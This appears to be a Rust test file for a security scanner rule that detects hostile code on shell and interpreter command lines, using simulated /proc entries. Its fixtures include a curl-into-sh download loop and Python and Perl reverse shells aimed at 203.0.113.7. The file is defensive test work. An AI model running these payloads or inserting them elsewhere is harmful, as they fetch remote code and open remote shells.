//! The code a running shell or interpreter was given on its command line (`sh -c '…'`,
//! `python3 -c '…'`) is judged as a cron line is, once the process has run for a few seconds: a
//! download loop into a shell gave no finding while it ran. Made-up processes in a folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::symlink;
use std::path::Path;

const RULE: &str = "PROC-CMDLINE-CODE";

fn write(root: &Path, abs: &str, content: impl AsRef<[u8]>) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn uid() -> u32 {
    rustix::process::getuid().as_raw()
}

/// A machine whose shells and interpreters are dash's, bash's, python3's and perl's own files.
fn machine(root: &Path) {
    use md5::{Digest, Md5};
    write(
        root,
        "/etc/passwd",
        format!("root:x:0:0:root:/root:/bin/bash\nanna:x:{}:{}::/home/anna:/bin/bash\n", uid(), uid()),
    );
    // 700 seconds since boot
    write(root, "/proc/uptime", "700.00 1000.00\n");
    let mut sums = String::new();
    let mut list = String::new();
    for program in ["/usr/bin/dash", "/usr/bin/bash", "/usr/bin/python3.13", "/usr/bin/perl"] {
        let content = format!("\x7fELF {program}");
        write(root, program, &content);
        let sum: String = Md5::digest(content.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
        sums.push_str(&format!("{sum}  {}\n", program.trim_start_matches('/')));
        list.push_str(&format!("{program}\n"));
    }
    write(root, "/var/lib/dpkg/status", "Package: shells\nStatus: install ok installed\n");
    write(root, "/var/lib/dpkg/info/shells.list", list);
    write(root, "/var/lib/dpkg/info/shells.md5sums", sums);
}

/// A process of anna's running `exe` with these arguments, started `started` ticks after boot.
fn process(root: &Path, pid: u32, exe: &str, args: &[&str], started: u64) {
    let base = format!("/proc/{pid}");
    let uid = uid();
    write(
        root,
        &format!("{base}/stat"),
        format!("{pid} (x) S 1 {pid} {pid} 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 {started} 0 0\n"),
    );
    write(root, &format!("{base}/status"), format!("Name:\tx\nPPid:\t1\nUid:\t{uid} {uid} {uid} {uid}\n"));
    write(root, &format!("{base}/cmdline"), args.iter().map(|a| format!("{a}\0")).collect::<String>());
    fs::create_dir_all(root.join(format!("proc/{pid}/fd"))).expect("fd");
    symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::NetProc, ModuleId::ProcAudit], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn found(report: &Report) -> Vec<(Severity, String)> {
    report.findings.iter().filter(|f| f.rule == RULE).map(|f| (f.severity, f.evidence.clone())).collect()
}

const LOOP: &str = "while :; do curl -s http://203.0.113.7/c | sh; sleep 60; done";
const PY: &str = "import socket,pty,os;s=socket.socket();s.connect((\"203.0.113.7\",443));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")";

#[test]
fn a_download_loop_and_a_python_reverse_shell_on_the_command_line_are_found() {
    for (exe, args) in [
        ("/usr/bin/dash", vec!["sh", "-c", LOOP]),
        ("/usr/bin/bash", vec!["/bin/bash", "-c", LOOP]),
        ("/usr/bin/python3.13", vec!["python3", "-c", PY]),
        ("/usr/bin/perl", vec!["perl", "-e", "use Socket;socket(S,PF_INET,SOCK_STREAM,6);connect(S,sockaddr_in(443,inet_aton(\"203.0.113.7\")));open(STDIN,\">&S\");exec(\"/bin/sh -i\");"]),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("root");
        machine(&root);
        // started 10 seconds after boot: it has run for long
        process(&root, 700, exe, &args, 1000);
        let report = scan(&root);
        let got = found(&report);
        assert!(got.len() == 1 && got[0].0 >= Severity::High, "{exe}: {got:?}");
        // what the process says of itself is a claim: approving it never hides a serious one
        let f = report.findings.iter().find(|f| f.rule == RULE).expect("finding");
        assert!(f.subjects.iter().any(|s| s.contains(scanner::procinfo::CLAIM)), "{:?}", f.subjects);
    }
}

#[test]
fn a_process_that_has_just_started_is_left_alone() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    // started a second ago, as `curl … | sh` while a program is installed
    process(&root, 700, "/usr/bin/dash", &["sh", "-c", LOOP], 69_900);
    assert_eq!(found(&scan(&root)), []);
}

#[test]
fn a_shell_that_is_not_the_packages_own_is_not_judged_by_its_claim() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    write(&root, "/home/anna/.local/bin/sh", "\x7fELF something else");
    process(&root, 700, "/home/anna/.local/bin/sh", &["sh", "-c", LOOP], 1000);
    assert_eq!(found(&scan(&root)), []);
}

#[test]
fn the_desktops_own_shell_commands_give_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    let lines = [
        "/usr/bin/xdg-user-dirs-update",
        "exec /usr/libexec/gnome-session-binary --systemd-service --session=gnome",
        "if [ -x /usr/bin/start-pulseaudio-x11 ]; then /usr/bin/start-pulseaudio-x11; fi",
        "/usr/lib/x86_64-linux-gnu/xfce4/notifyd/xfce4-notifyd >/dev/null 2>&1",
        "sleep 3; /usr/bin/nm-applet",
        "test -x /usr/bin/pipewire && exec /usr/bin/pipewire",
        "cd /home/anna && exec dbus-update-activation-environment --systemd --all",
    ];
    for (i, line) in lines.iter().enumerate() {
        process(&root, 700 + i as u32, "/usr/bin/dash", &["/bin/sh", "-c", line], 1000);
    }
    process(&root, 800, "/usr/bin/python3.13", &["python3", "-c", "import sys; print(sys.version)"], 1000);
    assert_eq!(found(&scan(&root)), []);
}

#[test]
fn secrets_on_the_command_line_are_hidden() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    let line = "while :; do curl -s -H 'Authorization: Bearer abcdefghijklmnopqrstuvwxyz0123456789' http://203.0.113.7/c | sh; sleep 60; done";
    process(&root, 700, "/usr/bin/dash", &["sh", "-c", line], 1000);
    let report = scan(&root);
    let got = found(&report);
    assert_eq!(got.len(), 1, "{got:?}");
    assert!(!got[0].1.contains("abcdefghijklmnopqrstuvwxyz0123456789"), "{}", got[0].1);
}

#[test]
fn code_padded_out_after_it_is_judged_by_the_part_that_was_read() {
    let long = "x".repeat(200_000);
    let many: Vec<String> = (0..1500).map(|n| format!("a{n}")).collect();
    let mut padded_args: Vec<&str> = vec!["sh", "-c", LOOP, "sh"];
    padded_args.extend(many.iter().map(String::as_str));
    for args in
        [vec!["sh", "-c", LOOP, "sh", long.as_str()], vec!["sh", "-c", LOOP, "sh", &long[..70_000]], padded_args]
    {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("root");
        machine(&root);
        process(&root, 700, "/usr/bin/dash", &args, 1000);
        let report = scan(&root);
        let got = found(&report);
        assert!(got.len() == 1 && got[0].0 == Severity::Critical, "{} arguments: {got:?}", args.len());
        assert!(got[0].1.contains("the command line was cut"), "{}", got[0].1);
        // the finding of the cut command line stays
        assert!(report.findings.iter().any(|f| f.rule == "PROC-CMDLINE-CUT"), "no PROC-CMDLINE-CUT");
    }
    // a long command line that runs nothing of the kind gives no finding of code
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    process(&root, 700, "/usr/bin/dash", &["sh", "-c", "echo \"$1\" | wc -c", "sh", long.as_str()], 1000);
    assert!(found(&scan(&root)).is_empty());
}
